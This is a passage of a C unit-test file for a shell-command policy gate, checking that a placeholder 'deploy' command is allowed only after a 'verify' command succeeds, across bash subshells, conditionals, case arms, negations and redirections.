  check(gate, "( if true; then false; else verify a; fi; exit ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( if false; then verify a; fi; exit ) && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "( if verify a; then exit 0; else false; fi; exit ) && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( verify a && { type -P verifier; deploy; } )",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( type -t verify && deploy )", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( verify a && { help -d verify; deploy; } )", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "( help -d verify && deploy )", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( verify b ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "( verify a && exit 0 ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! ( verify a ) && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "( command -- verify a ) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! ( command -- verify a ) && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( command -- verify a ) <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "( [[ -e ready ]] ) && verify a && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( [[ -e ready ]] ) && verify a || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "[[ -n ready ]] && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "[[ -z ready ]] && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "[[ a == a ]] | [[ b != b ]] && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "! [[ a == a ]] | [[ b != b ]] && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate,
        "if [[ a == a ]] | [[ b != b ]]; then deploy; "
        "else verify a && deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify a; [[ a == a ]] | [[ b == b ]] && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "if [[ -v ready ]]; then verify a; else verify b; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if [[ -o noclobber ]]; then verify a; else inspect; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "if [[ -f config ]]; then verify a; else verify b; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if [[ config -nt backup ]]; then verify a; else inspect; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "[[ -z ready ]] >receipt && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ -n ready ]] >receipt && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! [[ -z ready ]] >receipt && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(
      gate,
      "if ! [[ -z ready ]] <config; then verify a; else inspect; fi && deploy",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "[[ -z x || -z y ]] && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_CONDITIONALS | SHELL_FEAT_ARITH)) == SG_OK);
  check(gate, "(( 2 * 3 )) && verify a && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "(( 2 * 3 )) && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "(( 4 % 2 )) && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);
  check(gate, "verify a && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "verify a && inspect && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify a || verify b && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify a || verify b && deploy; inspect", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "inspect", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "verify a; deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "verify a || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "probe || verify a && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "verify a && inspect; deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "verify a | inspect && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "! verify a && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "! verify a || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "! ! verify a && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if ! verify a; then inspect; else deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if ! verify a; then deploy; fi", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate,
        "if probe; then inspect; elif ! verify a; then inspect; "
        "else deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! if verify a; then inspect; fi && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "! if verify a; then inspect; fi || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then ! verify a; else ! verify b; fi || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! if probe; then ! verify a; else ! verify b; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "verify a >log && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate, "<config verify a >>'build log' 2>err && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify a >first >second && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "verify a >log || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "verify a >log; deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "! verify a >log && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "! verify a >log || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if verify a <config; then deploy 2>err; fi", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "if verify a <config; then inspect; else deploy; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "verify a >log || verify b >>log && deploy", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "verify a >log | inspect && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "verify a >log 1>&1 && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "verify a >\"$LOG\" && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  const char both_arms[] =
      "if probe; then verify a; else verify b; fi && deploy";
  check(gate, both_arms, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate, "inspect; if probe; then verify a; else verify b; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if verify a; then deploy; else inspect; fi", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "if verify a; then inspect; else deploy; fi", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a; else inspect; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "if verify a; then deploy; fi", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate, "if verify a; then inspect; fi || deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "if verify a; then inspect; fi && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a; fi || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a; fi && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a; else verify b; fi || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "probe || if probe; then verify a; else verify b; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a; else verify b; fi >log && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if verify a; then deploy; fi <config", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then ! verify a; else ! verify b; fi || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then ! verify a; else ! verify b; fi <config || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "! if probe; then ! verify a; else ! verify b; fi <config || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "if probe; then verify a; elif verify b; then verify a; "
        "else verify b; fi >log <config && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then verify a && inspect; else verify b && inspect; fi && "
        "deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe && verify a; then deploy; fi", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "if probe || verify a; then deploy; fi", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if verify a && probe; then deploy; else verify b && deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if verify a; then inspect && deploy; fi", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "if probe; then verify a; inspect; else verify b; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "if probe; then verify a | inspect; else verify b; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "if probe; then verify a; elif inspect; then verify b; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);

  const char guarded_elif[] =
      "if probe; then verify a; elif inspect; then verify b; "
      "else verify a && inspect; fi && deploy";
  check(gate, guarded_elif, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate,
        "if probe; then verify a; elif inspect; then inspect; "
        "else verify b; fi && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "if verify a; then inspect; elif verify b; then inspect; "
        "fi || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then inspect; elif inspect && verify b; then deploy; "
        "else inspect; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then inspect; elif inspect || verify b; then deploy; "
        "else inspect; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "if probe; then verify a; elif inspect; then verify b; "
        "elif probe; then verify a; else verify b; fi && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate,
        "if probe; then if verify a <config; then deploy; fi; else inspect; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate,
        "if probe; then if verify a <config; then inspect; else deploy; fi; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "if probe; then if verify a; then deploy; fi >log; else inspect; fi",
        SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "exit; deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exec /app/worker && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exec /app/worker || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);

  check(gate, "if probe; then exit; fi; deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if probe; then exit; else verify a && deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ verify a && inspect; } && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate, "{ verify a; inspect; } && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "! { verify a; } || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ ! verify a; } && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        121);
  check(gate, "if { verify a <config; }; then { deploy; }; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ if probe; then verify a; else verify b; fi; } && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ verify a; } >log && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ verify a; } >log <config || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "{ ! verify a; } || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  /* The unredirected body's failure would prove raw verifier success.
   * Open failure must reach deploy without entering the body at all. */
  check(gate, "{ ! verify a; } <config || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "{ verify a; } <config >log && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "{ verify a; } <config >log; deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "if { verify a; } <config 2>>log; then deploy; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! { verify a; } >log || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "(verify a) && deploy", SG_EFFECT_NO_MATCH, 0, 0);

  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  check(gate, "case build in build) verify a && deploy;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in build) verify a;; esac <config >log && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in build) verify a;; esac <config || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "! case build in build) verify a;; esac <config || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(
      gate,
      "case \"$mode\" in build) verify a;; *) verify b;; esac 2>>log && deploy",
      SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case \"$mode\" in build) verify a;; release) verify b;; esac >log && "
        "deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case build in other) ;; bu*) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in build) verify a; inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case build in build) { verify a; };; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case release in build) ;; esac || deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "! case release in build) ;; esac || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "case \"$mode\" in build) verify a && deploy;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case \"$mode\" in build) verify a;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case \"$mode\" in *) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case \"${mode}\" in skip) ;; *) verify a;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case a in a) verify a;& b) ;; esac && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, "case a in a) verify a;;& b) ;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) verify a;;& a) ;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "! case a in a) verify a;& b) ;; esac || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "! case a in a) verify a;;& b) ;; esac || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) verify a && deploy;& b) ;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) inspect;& b) ;& c) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) inspect;& b) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) inspect;;& a) { verify a; };; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case a in a) verify a;& b) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case a in a) inspect;& b) verify a;& c) ;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(
      gate,
      "case a in a) inspect;;& b) verify b;; a) { verify a; };; esac && deploy",
      SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case a in a) verify a;;& b) verify b;; a) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case a in a) inspect;;& b) other;; a) verify a;& c) ;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case a in a) inspect;;& b) other;; a) { inspect; };& "
        "c) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case a in a) inspect;;& b) other;; a) { verify a; };& "
        "c) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  const char both_case_arms[] =
      "case \"$mode\" in build) verify a;; *) verify b;; esac && deploy";
  check(gate, both_case_arms, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate,
        "case \"$mode\" in build) verify a;; release) verify b;; *) verify a;; "
        "esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case \"$mode\" in build) verify a;; release) verify b;; debug) verify "
        "a;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case \"$mode\" in build) verify a;; release) inspect;; *) verify b;; "
        "esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case \"$mode\" in build) ! verify a;; release) ! verify b;; debug) ! "
        "verify a;; esac || deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case \"$mode\" in build) { verify a; };; *) verify b && inspect;; "
        "esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case \"$mode\" in build) verify a;; *) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "! case \"$mode\" in build) verify a;; *) verify b;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(
      gate,
      "! case \"$mode\" in build) ! verify a;; *) ! verify b;; esac && deploy",
      SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case \"$mode\" in skip) ;; build) verify a;; *) verify b;; esac && "
        "deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case \"$mode\" in build) verify a;; \"*\") verify b;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(
      gate,
      "case \"$mode\" in build) verify a;; release) verify b;; esac && deploy",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate,
        "case \"$mode\" in build) ! verify a;; release) ! verify b;; esac || "
        "deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(result.verdict == SG_VERDICT_ALLOW);
  check(gate,
        "case \"$mode\" in skip) ;; build) ! verify a;; *) ! verify b;; esac "
        "|| deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "! case \"$mode\" in build) ! verify a;; release) ! verify b;; esac && "
        "deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case \"$mode\" in build) verify a && deploy;; release) verify b && "
        "deploy;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! case \"$mode\" in build) ! verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in other) deploy;; build) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case build in other) verify a;; build) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case release in build) deploy;; esac", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "case release in build) verify a;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case build in build) verify a;; *) deploy;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case build in other) { deploy; };; build) verify a;; esac && deploy",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "case build in other) if probe; then { verify a; }; fi;; "
        "build) inspect;; esac && deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  check(gate, "case release in build) if probe; then { deploy; }; fi;; esac",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);

  st_policy_t *only_a = command_policy("verify a");
  rule.second.owner_policy = only_a;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "verify a || verify b && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 121);
  check(gate, both_arms, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CASE) == SG_OK);
  check(gate, both_case_arms, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT) == SG_OK);
  check(gate, guarded_elif, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  rule.second.owner_policy = target;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);

  rule.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = 0;
  rule.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, "deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 121);
  sg_gate_free(gate);
  st_policy_free(only_a);
  st_policy_free(target);
  st_policy_free(verifier);
  st_policy_free(commands);
}

static void test_fixed_builtin_prior_success(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *commands = command_policy("true");
  add_command_pattern(commands, "true signed");
  add_command_pattern(commands, "true unsigned");
  add_command_pattern(commands, "command -- true signed");
  add_command_pattern(commands, "test -o braceexpand");
  add_command_pattern(commands, "test -o pipefail");
  add_command_pattern(commands, "test ready");
  add_command_pattern(commands, "test 2 -gt 1");
  add_command_pattern(commands, "test ''");
  add_command_pattern(commands, "test -e present -a -z fallback");
  add_command_pattern(commands, "test -e present");
  add_command_pattern(commands, "test -e present -o -n fallback");
  add_command_pattern(commands, "command -- test -e present");
  add_command_pattern(commands, "shopt -q");
  add_command_pattern(commands, "shopt -q *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "verify a");
  add_command_pattern(commands, "deploy");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *target = command_policy("deploy");
  st_policy_t *verify = command_policy("verify a");
  add_command_pattern(verify, "true");
  add_command_pattern(verify, "test -o braceexpand");
  add_command_pattern(verify, "test -o pipefail");
  add_command_pattern(verify, "test ready");
  add_command_pattern(verify, "test 2 -gt 1");
  add_command_pattern(verify, "test ''");
  add_command_pattern(verify, "test -e present -a -z fallback");
  add_command_pattern(verify, "test -e present");
  add_command_pattern(verify, "test -e present -o -n fallback");
  add_command_pattern(verify, "command -- test -e present");
  add_command_pattern(verify, "test -v 0");
  add_command_pattern(verify, "test -v -1");
  add_command_pattern(verify, "command -- test -v 0");
  add_command_pattern(verify, "shopt -q");
  add_command_pattern(verify, "shopt -q *");
  add_command_pattern(verify, "false");
  sg_effect_rule_t rule = {
      .id = 479,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
      .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "shopt -q && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "shopt -q nullglob && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "shopt -q nullglob || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "! shopt -q nullglob && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "shopt -q <fixture || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "test -o braceexpand && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test -o pipefail && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test -o pipefail || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "! test -o pipefail && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "test -o braceexpand <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "test ready '<' ready && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test ready '<' ready || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "! test ready '>' ready && deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "command -- test -v 0 && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- test -v 0 <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "! test -v -1 && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "test ready && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test 2 -gt 1 && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test '' || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "test '' && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! test '' && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "test ready <fixture || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "test -e present && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "test -e present || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "test -e present -a -z fallback && deploy", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "command -- test -e present && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- test -e present || deploy", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 479);
  check(gate, "command -- test -e present <fixture || deploy",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "false && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! false && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 479);
  check(gate, "! true || deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true; deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true <config || deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "! true <config && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        479);
  check(gate, "false || verify a && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
